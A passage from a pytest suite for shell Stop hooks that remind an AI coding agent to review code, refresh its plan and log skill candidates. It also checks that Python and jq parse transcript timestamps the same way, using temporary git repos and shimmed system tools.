    assert "nothing to propose" in reason
    assert "repeat in another session or repo" in reason
    assert "memory" in reason


def _bash_call(command):
    return json.dumps(
        {
            "message": {
                "role": "assistant",
                "content": [
                    {"type": "tool_use", "name": "Bash", "input": {"command": command}}
                ],
            }
        }
    )


@pytest.mark.parametrize(
    "kwargs",
    [
        {"review_dir": False},  # the weekly-review setup isn't in use
        {"DEV_HOOKS_SKILL_CANDIDATES": "false"},
    ],
)
def test_skill_candidate_reminder_silent_when_off(tmp_path, kwargs):
    transcript = make_transcript(tmp_path / "t.jsonl", human_turns=6)
    r = _run_skill_candidate(tmp_path, transcript, DEV_HOOKS_FACTS_FILE=None, **kwargs)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


@pytest.mark.parametrize(
    "turns, extra",
    [
        (5, []),  # too short to have worked anything out
        (6, [SKILL_SENTINEL]),  # already asked this session
        (6, [_memory_write(QUEUE)]),  # already proposed this session
        # ... or appended through Bash, as most sessions do
        (6, [_bash_call(f"cat >> {QUEUE} <<'EOF'\n## 2026-11-05 · x\nEOF")]),
        (6, [_bash_call(f"cat <<'EOF' >>'{QUEUE}'\n## x\nEOF")]),
        (6, [_bash_call(f"printf '%s' \"$E\" | tee -a {QUEUE} >/dev/null")]),
        (
            6,
            [
                _bash_call(
                    'printf "%s\\n" "$E" >> '
                    '"${XDG_DATA_HOME:-$HOME/.local/share}/dev-hooks/skill-candidates.md"'
                )
            ],
        ),
    ],
)
def test_skill_candidate_reminder_silent(tmp_path, turns, extra):
    transcript = make_transcript(
        tmp_path / "t.jsonl", human_turns=turns, extra_lines=extra
    )
    r = _run_skill_candidate(tmp_path, transcript, DEV_HOOKS_FACTS_FILE=None)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_skill_candidate_reminder_counts_a_proposal_a_subagent_wrote(tmp_path):
    transcript = make_transcript(tmp_path / "t.jsonl", human_turns=6)
    facts = tmp_path / "facts.json"
    facts.write_text(
        json.dumps({"repos": [{"root": None, "files": [QUEUE], "added": 9}]})
    )
    r = _run_skill_candidate(tmp_path, transcript, DEV_HOOKS_FACTS_FILE=str(facts))
    assert stop_allowed(r)


def test_skill_candidate_reminder_counts_a_bash_append_a_subagent_ran(tmp_path):
    transcript = make_transcript(tmp_path / "t.jsonl", human_turns=6)
    facts = tmp_path / "facts.json"
    facts.write_text(
        json.dumps({"repos": [], "bashNamed": {"/dev-hooks/skill-candidates.md": 1}})
    )
    r = _run_skill_candidate(tmp_path, transcript, DEV_HOOKS_FACTS_FILE=str(facts))
    assert stop_allowed(r)


@pytest.mark.parametrize(
    "command",
    [
        "cat >> /repo/plans/skill-candidates.md <<EOF\nEOF",  # another file
        # only reading the queue is not proposing
        f"cat {QUEUE}",
        f"rg -n 'Status: open' {QUEUE}",
        f"sed -n 1,40p {QUEUE} > /tmp/q.txt",
        f"cat {QUEUE} | tee /tmp/q.txt",
        f"cp {QUEUE} {QUEUE}.bak && echo x >> {QUEUE}.bak",
    ],
)
def test_skill_candidate_reminder_fires_when_bash_does_not_write_the_queue(
    tmp_path, command
):
    transcript = make_transcript(
        tmp_path / "t.jsonl", human_turns=6, extra_lines=[_bash_call(command)]
    )
    r = _run_skill_candidate(tmp_path, transcript, DEV_HOOKS_FACTS_FILE=None)
    assert stop_blocked(r)


# ── plan-reminder.sh ────────────────────────────────────────────────────────────────
def _plan_env(tmp_path, session="plan-session"):
    """Isolate the hook's state dir per test, and give it a stable session id."""
    return base_env(TMPDIR=str(tmp_path / "state")), json.dumps({"session_id": session})


def _write_plan(tmp_path, *, age):
    plan = tmp_path / ".claude" / "current_plan.md"
    plan.parent.mkdir(exist_ok=True)
    plan.write_text("# plan\n")
    stamp = time.time() - age
    os.utime(plan, (stamp, stamp))
    return plan


def test_plan_reminder_silent_without_plan(tmp_path):
    env, stdin = _plan_env(tmp_path)
    r = run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_plan_reminder_fires_for_stale_plan(tmp_path):
    _write_plan(tmp_path, age=200)  # > 120s threshold
    env, stdin = _plan_env(tmp_path)
    r = run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert r.returncode == 0
    assert "REMINDER:" in r.stdout


def test_plan_reminder_silent_for_fresh_plan(tmp_path):
    _write_plan(tmp_path, age=10)  # inside the 120s threshold
    env, stdin = _plan_env(tmp_path)
    r = run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_plan_reminder_does_not_repeat_for_an_unchanged_plan(tmp_path):
    """The Stop hook runs on every stop; an untouched plan must be nagged about once.

    Without a re-arm this fired on every single stop for the rest of the session —
    84 times in one session in the 2026-08-20 fire log.
    """
    _write_plan(tmp_path, age=200)
    env, stdin = _plan_env(tmp_path)
    first = run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert "REMINDER:" in first.stdout

    for _ in range(3):
        again = run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin)
        assert again.returncode == 0
        assert again.stdout.strip() == ""


def test_plan_reminder_rearms_after_the_plan_is_updated(tmp_path):
    """Once the plan is actually touched, a later staleness is worth one more nudge."""
    _write_plan(tmp_path, age=200)
    env, stdin = _plan_env(tmp_path)
    assert (
        "REMINDER:"
        in run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin).stdout
    )
    assert (
        run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin).stdout.strip()
        == ""
    )

    _write_plan(tmp_path, age=300)  # a different mtime => the plan moved on
    r = run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin)
    assert "REMINDER:" in r.stdout


def test_plan_reminder_state_is_per_session(tmp_path):
    """Two sessions in one repo must each get their own reminder."""
    _write_plan(tmp_path, age=200)
    env, stdin_a = _plan_env(tmp_path, session="session-a")
    _, stdin_b = _plan_env(tmp_path, session="session-b")
    assert (
        "REMINDER:"
        in run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin_a).stdout
    )
    assert (
        "REMINDER:"
        in run_hook("plan-reminder.sh", cwd=tmp_path, env=env, stdin=stdin_b).stdout
    )


# ── review-reminder.sh ──────────────────────────────────────────────────────────────
def _review_payload(tmp_path, extra_lines=None, started="2000-01-01T00:00:00.000Z"):
    # Mirrors a real transcript: a timestamped first line (the session start the
    # committed-work gate measures from) plus the skill_listing attachment that names every
    # installed skill — so a guard that greps for the bare name "code-review" instead of
    # walking tool_use blocks fails here rather than silently in production.
    listing = json.dumps(
        {
            "timestamp": started,
            "attachment": {
                "type": "skill_listing",
                "content": "code-review: Review the current diff for correctness bugs",
            },
        }
    )
    transcript = tmp_path / "t.jsonl"
    lines = [listing, *_wrote_all(tmp_path), *(extra_lines or [])]
    transcript.write_text("\n".join(lines) + "\n")
    return json.dumps({"transcript_path": str(transcript), "session_id": tmp_path.name})


def _run_review(tmp_path, payload):
    """Hermetic per test through conftest's XDG_STATE_HOME, where the nudge counter and
    re-arm baseline live — otherwise state from an earlier run leaks in through "nosession"."""
    return run_hook(
        "review-reminder.sh",
        cwd=tmp_path,
        stdin=payload,
        env=base_env(TMPDIR=str(tmp_path)),
    )


REVIEW_LINE = json.dumps(
    {"message": {"content": [{"type": "tool_use", "input": {"skill": "code-review"}}]}}
)


def _code_lines(n, start=0):
    return "".join(f"x{i} = {i}\n" for i in range(start, start + n))


def test_review_reminder_silent_outside_git(tmp_path):
    r = run_hook("review-reminder.sh", cwd=tmp_path, stdin=json.dumps({}))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_review_reminder_fires_on_unreviewed_code(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")  # untracked code change
    r = _run_review(tmp_path, _review_payload(tmp_path))
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[review-reminder]")


def test_review_reminder_silent_after_review(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "changed.py").write_text("x = 1\n")
    payload = _review_payload(tmp_path, extra_lines=[REVIEW_LINE])
    r = _run_review(tmp_path, payload)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_review_reminder_fires_on_committed_only_work(tmp_path):
    # The headline fix: commit-as-you-go leaves a clean tree, and the old porcelain-only
    # gate went silent on exactly those sessions. The commit is dated after the fixture
    # session start, so reminder_session_files must still see it.
    run = init_git_repo(tmp_path)
    (tmp_path / "seed.txt").write_text("seed\n")
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    (tmp_path / "feature.py").write_text(_code_lines(30))
    _commit_dated(tmp_path, run, "2024-01-01T12:00:00", msg="feature")
    assert (
        subprocess.run(
            ["git", "status", "--porcelain"],
            cwd=tmp_path,
            capture_output=True,
            text=True,
        ).stdout.strip()
        == ""
    )  # tree really is clean
    r = _run_review(tmp_path, _review_payload(tmp_path))
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[review-reminder]")


def test_review_reminder_keeps_asking_while_unreviewed(tmp_path):
    # A substantial change earns repeated nudges — a single fire is easy to acknowledge and
    # then ignore — but the count is bounded so a Claude that cannot review still stops.
    init_git_repo(tmp_path)
    (tmp_path / "big.py").write_text(_code_lines(30))
    payload = _review_payload(tmp_path)
    blocks = [stop_blocked(_run_review(tmp_path, payload)) for _ in range(4)]
    assert blocks == [True, True, True, False]


def test_review_reminder_nudges_small_change_only_once(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "tiny.py").write_text("x = 1\n")
    payload = _review_payload(tmp_path)
    assert stop_blocked(_run_review(tmp_path, payload))
    assert stop_allowed(_run_review(tmp_path, payload))


def test_review_reminder_nudge_budget_is_per_repo(tmp_path):
    # One session stops in the main checkout and in its worktrees; spending the budget in
    # one must not silence the others, as the re-arm baselines already don't.
    repos = [tmp_path / "main", tmp_path / "worktree"]
    for repo in repos:
        repo.mkdir()
        init_git_repo(repo)
        (repo / "tiny.py").write_text("x = 1\n")
    payload = _review_payload(tmp_path)
    assert stop_blocked(_run_review(repos[0], payload))
    assert stop_allowed(_run_review(repos[0], payload))
    assert stop_blocked(_run_review(repos[1], payload))


def test_review_reminder_refires_when_code_grows_after_review(tmp_path):
    # A review that ran seeds the baseline; code written afterwards makes it stale.
    init_git_repo(tmp_path)
    f = tmp_path / "mod.py"
    f.write_text(_code_lines(5))
    payload = _review_payload(tmp_path, extra_lines=[REVIEW_LINE])
    assert stop_allowed(_run_review(tmp_path, payload))  # baseline seeded
    assert stop_allowed(_run_review(tmp_path, payload))  # nothing changed: no loop
    f.write_text(_code_lines(40))
    r = _run_review(tmp_path, payload)
    assert stop_blocked(r)
    assert_json_with(r.stdout, "stale")


def test_review_reminder_ignores_command_name_lookalike(tmp_path):
    """A transcript line that merely *contains* both "command-name" and a needle is not an
    invocation. Real transcripts hit this every session: one line carries a whole API
    request, in which the Skill tool's schema documents the "<command-name> block" while the
    skill listing separately names code-review. Treating that as a review pinned the hook to
    its already-reviewed branch in every session in this repo."""
    init_git_repo(tmp_path)
    (tmp_path / "big.py").write_text(_code_lines(30))
    lookalike = json.dumps(
        {
            "schema": "If a `<command-name>` block is already present this turn, "
            "the skill is loaded.",
            "listing": "code-review: Review the current diff for correctness bugs",
        }
    )
    payload = _review_payload(tmp_path, extra_lines=[lookalike])
    r = _run_review(tmp_path, payload)
    assert stop_blocked(r)
    # The un-reviewed wording, not the stale-review wording.
    assert "have not run a code review" in r.stdout
    assert "stale" not in r.stdout


def test_review_reminder_honors_a_real_slash_command(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "big.py").write_text(_code_lines(30))
    real = json.dumps({"text": "<command-name>code-review</command-name>"})
    r = _run_review(tmp_path, _review_payload(tmp_path, extra_lines=[real]))
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


# ── reminder_session_files / _added_lines (lib behaviour the hooks all sit on) ───────
def _lib_probe(tmp_path, transcript, script, env=None):
    """Source the lib in a scratch repo and print what a helper actually returns. The Stop
    fixtures all pin the session start to 2000-01-01, so the mtime filter and the size cap
    below are never exercised through a hook — they need a probe of their own."""
    # .txt, not .sh: the probe lives inside the scratch repo, and a *.sh there would be
    # counted as untracked code by the very helper under test.
    probe = tmp_path / "probe.txt"
    probe.write_text(
        f'source "$1/reminder-common.sh"\nTRANSCRIPT="$2"\nSESSION=p\n{script}\n'
    )
    return subprocess.run(
        ["bash", str(probe), str(HOOKS / "lib"), str(transcript)],
        cwd=str(tmp_path),
        capture_output=True,
        text=True,
        env=env,
    ).stdout.strip()


def _dated_transcript(tmp_path, started):
    t = tmp_path / "t.jsonl"
    t.write_text(
        "\n".join([json.dumps({"timestamp": started}), *_wrote_all(tmp_path)]) + "\n"
    )
    return t


def test_changed_files_reads_paths_with_spaces_and_renames(tmp_path):
    # Porcelain v1 quotes a path holding a space and prints a rename as "old -> new";
    # `awk '{print $NF}'` kept only the last word of either.
    run = init_git_repo(tmp_path)
    for name in ("old name.py", "keep.py"):
        (tmp_path / name).write_text("x = 1\n")
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    run("mv", "old name.py", "new name.py")
    (tmp_path / "keep.py").write_text("x = 2\n")
    (tmp_path / "a b.py").write_text("y = 1\n")
    t = _dated_transcript(tmp_path, "2020-01-01T00:00:00.000Z")
    out = _lib_probe(tmp_path, t, 'reminder_changed_files; printf "%s\\n" "$CHANGED"')
    py = sorted(line for line in out.splitlines() if line.endswith(".py"))
    assert py == ["a b.py", "keep.py", "new name.py"], out


def test_session_files_excludes_long_standing_untracked(tmp_path):
    # An old untracked scratch dir is not this session's work; counting it tripped
    # big-change-reminder's size gate in every session.
    run = init_git_repo(tmp_path)
    (tmp_path / "seed.txt").write_text("s\n")
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    (tmp_path / "old.py").write_text("x = 1\n")
    (tmp_path / "new.py").write_text("y = 2\n")
    os.utime(tmp_path / "old.py", (0, 946684800))  # 2000-01-01
    t = _dated_transcript(tmp_path, "2020-01-01T00:00:00.000Z")
    out = _lib_probe(
        tmp_path, t, 'reminder_untracked_since "*.py" | sort | tr "\\n" " "'
    )
    assert "new.py" in out
    assert "old.py" not in out


def test_session_added_lines_skips_huge_untracked_file(tmp_path):
    # `-size -1M` rounds up and so matched only EMPTY files; the cap is in bytes. A widened
    # pathspec would otherwise read a multi-hundred-MB artifact into a shell variable.
    init_git_repo(tmp_path)
    (tmp_path / "small.py").write_text("a = 1\n")
    (tmp_path / "big.py").write_text("b = 2\n" * 200_000)  # ~1.2 MB
    assert (tmp_path / "big.py").stat().st_size > 1_048_576
    t = _dated_transcript(tmp_path, "2000-01-01T00:00:00.000Z")
    out = _lib_probe(
        tmp_path, t, 'reminder_session_added_lines; printf "%s\\n" "$REPLY" | grep -c .'
    )
    assert out == "1", f"expected only small.py's line, got {out}"


def _untracked_probe_repo(tmp_path):
    run = init_git_repo(tmp_path)
    (tmp_path / "seed.txt").write_text("s\n")
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    (tmp_path / "old.py").write_text("x = 1\n")
    (tmp_path / "new.py").write_text("y = 2\n")
    os.utime(tmp_path / "old.py", (0, 946684800))  # 2000-01-01, before the session
    # Explicitly in the past, not "just now": a whole-second epoch of *now* would still be
    # older than a file written microseconds ago, so a same-instant mtime lets a broken
    # "session start = now" pass by accident.
    os.utime(tmp_path / "new.py", (0, int(time.time()) - 600))
    return _dated_transcript(tmp_path, "2020-01-01T00:00:00.000Z")


def _shim_dir(tmp_path, name, body):
    d = tmp_path / f"shim-{name}"
    d.mkdir(exist_ok=True)
    (d / name).write_text(body)
    (d / name).chmod(0o755)
    return d


def test_untracked_since_needs_neither_date_nor_find(tmp_path):
    """The session filter runs in python, so no shell date/find dialect can change it.

    Both tools are shimmed to misbehave the way BSD does — `date -d` exiting 0 with the
    CURRENT time (there `-d` sets the kernel DST value), and `find` failing outright. Each
    of those silently returned an empty list in earlier shell implementations, which reads
    exactly like "this session did no work"."""
    t = _untracked_probe_repo(tmp_path)
    shim = _shim_dir(
        tmp_path,
        "date",
        f'#!/bin/sh\n[ "$1" = "--version" ] && exit 1\necho {int(time.time())}\n',
    )
    (shim / "find").write_text("#!/bin/sh\nexit 1\n")
    (shim / "find").chmod(0o755)
    env = base_env(PATH=f"{shim}:{os.environ['PATH']}")
    out = _lib_probe(
        tmp_path, t, 'reminder_untracked_since "*.py" | sort | tr "\\n" " "', env=env
    )
    assert "new.py" in out, f"broken date/find changed the result: {out!r}"
    assert "old.py" not in out


def test_untracked_since_over_reports_without_python3(tmp_path):
    # python3 absent: list every untracked file rather than none. An empty result would be
    # indistinguishable from "the session did no work" — the failure this whole helper
    # exists to avoid.
    t = _untracked_probe_repo(tmp_path)
    shim = _shim_dir(tmp_path, "python3", "#!/bin/sh\nexit 127\n")
    env = base_env(PATH=f"{shim}:{os.environ['PATH']}")
    out = _lib_probe(
        tmp_path, t, 'reminder_untracked_since "*.py" | sort | tr "\\n" " "', env=env
    )
    assert "new.py" in out and "old.py" in out


def test_added_lines_counts_nothing_without_python3(tmp_path):
    """Without python3 the session's own files cannot be read from the transcript. In a
    checkout other sessions share, over-reporting would charge this session with their
    work, so the count is empty."""
    init_git_repo(tmp_path)
    (tmp_path / "n.py").write_text("# a\n# b\n# c\n")
    t = _dated_transcript(tmp_path, "2000-01-01T00:00:00.000Z")
    shim = _shim_dir(tmp_path, "python3", "#!/bin/sh\nexit 127\n")
    env = base_env(PATH=f"{shim}:{os.environ['PATH']}")
    out = _lib_probe(
        tmp_path,
        t,
        'reminder_session_added_lines; printf "%s\\n" "$REPLY" | grep -c .',
        env=env,
    )
    assert out == "0", f"expected no lines without python3, got {out}"


@pytest.mark.parametrize(
    "first_line",
    ["[1, 2, 3]", '{"timestamp": 12345}', "not json at all", '{"timestamp": null}'],
)
def test_session_start_tolerates_odd_first_lines(tmp_path, first_line):
    """A transcript's first line is not always a message object — it can be a
    queue-operation record — and a timestamp is not always a string. Narrow exception
    handling raised AttributeError here, which surfaced as a traceback on hook stderr and
    an empty count."""
    t = tmp_path / "odd.jsonl"
    t.write_text(first_line + "\n")
    r = subprocess.run(
        [
            "python3",
            "-c",
            (
                "import sys; sys.path.insert(0, sys.argv[1]);"
                "from hook_helpers import session_start, session_start_epoch;"
                "print(repr(session_start_epoch(session_start(sys.argv[2]))))"
            ),
            str(HOOKS / "lib"),
            str(t),
        ],
        capture_output=True,
        text=True,
    )
    assert r.returncode == 0, r.stderr
    assert r.stdout.strip() == "None"
    assert r.stderr.strip() == ""


@pytest.mark.parametrize("use_python3", [True, False])
@pytest.mark.parametrize(
    ("first_line", "expected"),
    [
        ('{"timestamp": 12345}', ""),
        ('{"timestamp": "hello world"}', ""),
        # Date-SHAPED but not a real date: passes the jq mirror's `YYYY-` check, so it
        # catches a python branch that falls through to jq on an empty (= rejected) answer.
        ('{"timestamp": "2026-13-45T99:99:99.000Z"}', ""),
        # Each of these slipped through a glob-based mirror: day 32 and day 00 both match
        # `[0-3][0-9]`, and a trailing `*` accepts anything after a valid date. git does not
        # reject them either — it silently reinterprets them under --since=.
        ('{"timestamp": "2026-01-32T00:00:00.000Z"}', ""),
        ('{"timestamp": "2026-01-00T00:00:00.000Z"}', ""),
        ('{"timestamp": "2026-01-01Tgarbage"}', ""),
        # Valid shapes the mirror must still accept.
        ('{"timestamp": "2026-09-22"}', "2026-09-22"),
        ('{"timestamp": "2026-09-22T13:45:59+02:00"}', "2026-09-22T13:45:59+02:00"),
        ("[1, 2, 3]", ""),
        ("not json", ""),
        ('{"timestamp": "2026-09-22T00:00:00.000Z"}', "2026-09-22T00:00:00.000Z"),
    ],
)
def test_session_since_rejects_non_date_timestamps(
    tmp_path, first_line, expected, use_python3
):
    """`git log --since=12345` returns zero commits rather than erroring, so a numeric
    timestamp made the session's committed work vanish and the re-arming Stop hooks go
    quiet. Both paths are checked: the python helper, and the jq shape-check used when
    python3 is unavailable — they must not drift."""
    t = tmp_path / "t.jsonl"
    t.write_text(first_line + "\n")
    env = base_env()
    if not use_python3:
        shim = _shim_dir(tmp_path, "python3", "#!/bin/sh\nexit 127\n")
        env = base_env(PATH=f"{shim}:{os.environ['PATH']}")
    out = _lib_probe(
        tmp_path, t, 'reminder_session_since; printf "%s" "$REPLY"', env=env
    )
    assert out == expected


@pytest.mark.parametrize("use_python3", [True, False])
@pytest.mark.parametrize(
    "lead",
    [
        # Remote Control sessions open with these: 98 of 137 transcripts in Oct–Nov 2026.
        ['{"type": "bridge-session", "sessionId": "s"}'],
        ['{"type": "session-owner"}', '{"type": "ai-title", "title": "t"}'],
        ["[1, 2, 3]", "not json"],
    ],
)
def test_session_since_skips_leading_records_without_a_timestamp(
    tmp_path, lead, use_python3
):
    t = tmp_path / "t.jsonl"
    stamp = "2026-11-05T08:07:00.000Z"
    later = json.dumps({"type": "user", "timestamp": "2026-11-05T09:00:00.000Z"})
    t.write_text("\n".join([*lead, json.dumps({"timestamp": stamp}), later]) + "\n")
    env = base_env()
    if not use_python3:
        shim = _shim_dir(tmp_path, "python3", "#!/bin/sh\nexit 127\n")
        env = base_env(PATH=f"{shim}:{os.environ['PATH']}")
    out = _lib_probe(
        tmp_path, t, 'reminder_session_since; printf "%s" "$REPLY"', env=env
    )
    assert out == stamp


@pytest.mark.parametrize("use_python3", [True, False])
@pytest.mark.parametrize(
    ("lines", "expected"),
    [
        # The scan's edge: a stamp on its last line is found, one past it is not.
        (
            ["{}"] * 49 + ['{"timestamp": "2026-11-05T08:00:00Z"}'],
            "2026-11-05T08:00:00Z",
        ),
        (["{}"] * 50 + ['{"timestamp": "2026-11-05T08:00:00Z"}'], ""),
        # A stamp holding a newline is rejected whole, not cut to its date.
        (['{"timestamp": "2026-11-05\\nT09:00:00Z"}'], ""),
        # A bare CR does not end a line, on either path.
        (
            ['{"type": "x", "note": "a\rb"}', '{"timestamp": "2026-11-05T08:00:00Z"}'],
            "2026-11-05T08:00:00Z",
        ),
    ],
    ids=["last-scanned-line", "past-the-scan", "newline-in-stamp", "bare-cr"],
)
def test_session_start_python_and_jq_agree_on_edges(
    tmp_path, lines, expected, use_python3
):
    sys.path.insert(0, str(HOOKS / "lib"))
    from hook_helpers import SESSION_START_SCAN

    assert SESSION_START_SCAN == 50
    lib = (HOOKS / "lib" / "reminder-common.sh").read_text()
    assert f'head -n {SESSION_START_SCAN} "$TRANSCRIPT"' in lib
    t = tmp_path / "t.jsonl"
    t.write_bytes(("\n".join(lines) + "\n").encode())
    env = base_env()
    if not use_python3:
        shim = _shim_dir(tmp_path, "python3", "#!/bin/sh\nexit 127\n")
        env = base_env(PATH=f"{shim}:{os.environ['PATH']}")
    out = _lib_probe(
        tmp_path, t, 'reminder_session_since; printf "%s" "$REPLY"', env=env
    )
    assert out == expected  # fmt: skip


# session_start needs .timestamp() to succeed, which underflows for instants within the
# local UTC offset of datetime.min. Which stamps those are depends on the machine's
# timezone, so the shell mirror cannot match portably; it over-accepts them, passing a
# value to git rather than blanking REPLY. Exactly one entry, named rather than skipped by
# a pattern — a broad exclusion here would hide the drift this sweep exists to find.
_TIMEZONE_DEPENDENT_STAMPS = {"0001-01-01"}


def _generated_stamps():
    """Stamps spanning the grammar's edges, generated rather than chosen.

    Hand-picked cases are why this mirror drifted through four review rounds: each round
    fixed the example the review named while the two implementations stayed different. An
    independent fuzz of one such "fixed" regex found 192 disagreements a 22-case list had
    missed. Here the oracle picks the cases."""
    out = []
    # Boundaries, not ranges: the suite runs on every Stop, so the sweep is kept to a
    # couple of seconds. A full cartesian product found nothing these edges miss.
    # 0001 and 0002 straddle where .timestamp() starts working, which is part of
    # session_start's contract and not of fromisoformat's.
    # 2000 is the only %400 leap case and 0002 the only year just past where .timestamp()
    # starts working; a speed trim dropped both, leaving those branches live but
    # unexercised. Mutation-checked: without 2000, breaking the %400 test still passes.
    for year in ("0000", "0001", "0002", "1900", "2000", "2024"):
        # 12 is the only month that exercises the upper bound on the ACCEPT side, and 28
        # the only day that distinguishes February's 28 from a wrong 27 — both dropped by
        # the same speed trim as the years above.
        # Every 30-day month, not just one: the mirror lists them as `4 | 6 | 9 | 11`, and
        # with only 04 present, dropping any of the others from that alternation survives.
        for month in ("00", "02", "04", "06", "09", "11", "12", "13"):
            for day in ("00", "01", "28", "29", "30", "31", "32"):
                out.append(f"{year}-{month}-{day}")
    base = "2026-09-22"
    for hour in ("00", "23", "24", "25"):
        for minute in ("00", "59", "60"):
            for second in ("", "59", "60"):
                stamp = f"{base}T{hour}:{minute}" + (f":{second}" if second else "")
                out += [stamp, stamp + "Z"]
    # Offsets are the case a character class cannot get right: fromisoformat takes any
    # offset whose TOTAL is under 24h, so +02:99 is valid (it normalises to +03:39).
    for sign in "+-":
        for off_h in ("00", "14", "24"):
            for off_m in ("00", "99"):
                # Both separator styles, WITH and WITHOUT a seconds field, plus the mixed
                # forms. The offset-seconds branch previously had zero cases here, which is
                # how a grammar accepting "+0000:30" passed a green sweep.
                # 123456/1234567 push the body past 13 characters — the length the
                # grammar used to cap at, which silently rejected what isoformat() emits.
                for off_s in ("", "99", "30.500", "00.123456", "30.1234567"):
                    colon = f"{sign}{off_h}:{off_m}" + (f":{off_s}" if off_s else "")
                    plain = f"{sign}{off_h}{off_m}" + (off_s if off_s else "")
                    mixed_a = f"{sign}{off_h}{off_m}" + (f":{off_s}" if off_s else "")
                    mixed_b = f"{sign}{off_h}:{off_m}" + (off_s if off_s else "")
                    for tail in (colon, plain, mixed_a, mixed_b):
                        out.append(f"{base}T13:45:59{tail}")
                out.append(f"{base}T13:45:59{sign}{off_h}")
    rng = random.Random(7)
    for _ in range(50):
        out.append(
            "".join(rng.choice("0123456789-:TZ+. ") for _ in range(rng.randint(1, 26)))
        )
    out += ["hello world", "2026-9-2", "2026", "2026-09", f"{base}Tgarbage"]
    return out


def test_jq_stamp_mirror_agrees_with_python(tmp_path):
    """Every generated stamp must get the same verdict from the shell mirror and from
    datetime.fromisoformat. One bash process walks the whole sweep, so this stays fast."""
    stamps = _generated_stamps()
    shim = _shim_dir(tmp_path, "python3", "#!/bin/sh\nexit 127\n")
    probe = tmp_path / "sweep.txt"
    probe.write_text(
        'source "$1/reminder-common.sh"\n'
        "while IFS= read -r stamp; do\n"
        '  printf \'{"timestamp": "%s"}\\n\' "$stamp" > "$2/t.jsonl"\n'
        '  TRANSCRIPT="$2/t.jsonl"\n'
        "  reminder_session_since\n"
        '  printf \'%s\\t%s\\n\' "$stamp" "$REPLY"\n'
        'done < "$2/stamps.txt"\n'
    )
    # one jq spawn per stamp: split across concurrent bash processes, every stamp still checked
    chunks = 8
    procs = []
    for i in range(chunks):
        work = tmp_path / f"chunk{i}"
        work.mkdir()
        (work / "stamps.txt").write_text("\n".join(stamps[i::chunks]) + "\n")
        procs.append(
            subprocess.Popen(
                ["bash", str(probe), str(HOOKS / "lib"), str(work)],
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True,
                env=base_env(PATH=f"{shim}:{os.environ['PATH']}"),
            )
        )
    got = {}
    for proc in procs:
        out, err = proc.communicate()
        assert proc.returncode == 0, err
        for line in out.splitlines():
            stamp, _, reply = line.partition("\t")
            got[stamp] = reply

    # The oracle is hook_helpers.session_start itself, not a reimplementation of what it
    # is thought to do. An earlier version of this test used datetime.fromisoformat, which
    # is only half the contract — session_start also requires .timestamp() to succeed — so
    # it asserted the mirror's answer for "0001-01-01" was right when python returns "".
    # Reimplementing the oracle reintroduces exactly the drift the sweep exists to catch.
    sys.path.insert(0, str(HOOKS / "lib"))
    from hook_helpers import session_start

    oracle = tmp_path / "oracle.jsonl"
    disagreements = []
    for stamp in stamps:
        if not stamp:
            continue
        oracle.write_text(json.dumps({"timestamp": stamp}) + "\n")
        expected = session_start(str(oracle))
        if stamp in _TIMEZONE_DEPENDENT_STAMPS:
            continue
        if got.get(stamp, "<missing>") != expected:
            disagreements.append((stamp, expected, got.get(stamp, "<missing>")))
    assert not disagreements, (
        f"{len(disagreements)} of {len(stamps)} stamps disagree "
        f"(python, mirror): {disagreements[:10]}"
    )


# ── session-start cache ─────────────────────────────────────────────────────────────
STOP_HOOKS_USING_SINCE = [
    "review-reminder.sh",
    "compress-comments-reminder.sh",
    "big-change-reminder.sh",
    "missing-test-reminder.sh",
    "verify-work.sh",
]


def _python_import_log_shim(tmp_path):
    """python3 that logs each spawn's hook_helpers import, then runs the real interpreter."""
    log = tmp_path / "py.log"
    body = (
        "#!/bin/bash\n"
        'src=$(mktemp); cat >"$src"\n'
        f"grep -oE 'from hook_helpers import .*' \"$src\" | head -n1 >>'{log}'\n"
        f'"{shutil.which("python3")}" "$@" <"$src"; rc=$?; rm -f "$src"; exit $rc\n'
    )
    return _shim_dir(tmp_path, "python3", body), log


@requires_python3
def test_stop_hooks_compute_session_start_once_per_session(tmp_path):
    """Session start is fixed per session: one python computation across all Stop hooks."""
    run = init_git_repo(tmp_path)
    (tmp_path / "seed.txt").write_text("seed\n")
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    (tmp_path / "mod.py").write_text(_code_lines(30))
    shim, log = _python_import_log_shim(tmp_path)
    env = base_env(
        PATH=f"{shim}:{os.environ['PATH']}",
        TMPDIR=str(tmp_path),
        DEV_HOOKS_VERIFY_TESTS="off",
    )
    payload = _stop_payload(tmp_path)
    for _ in range(2):
        for hook in STOP_HOOKS_USING_SINCE:
            run_hook(hook, cwd=tmp_path, stdin=payload, env=env)
    imports = log.read_text().splitlines()
    assert any("untracked_since" in i for i in imports), (
        imports
    )  # the shim saw the hooks
    assert imports.count("from hook_helpers import session_start") == 1, imports
    # untracked helpers receive the cached value
    assert not [i for i in imports if "session_start," in i], imports


def test_session_since_cache_is_per_session_and_transcript(tmp_path):
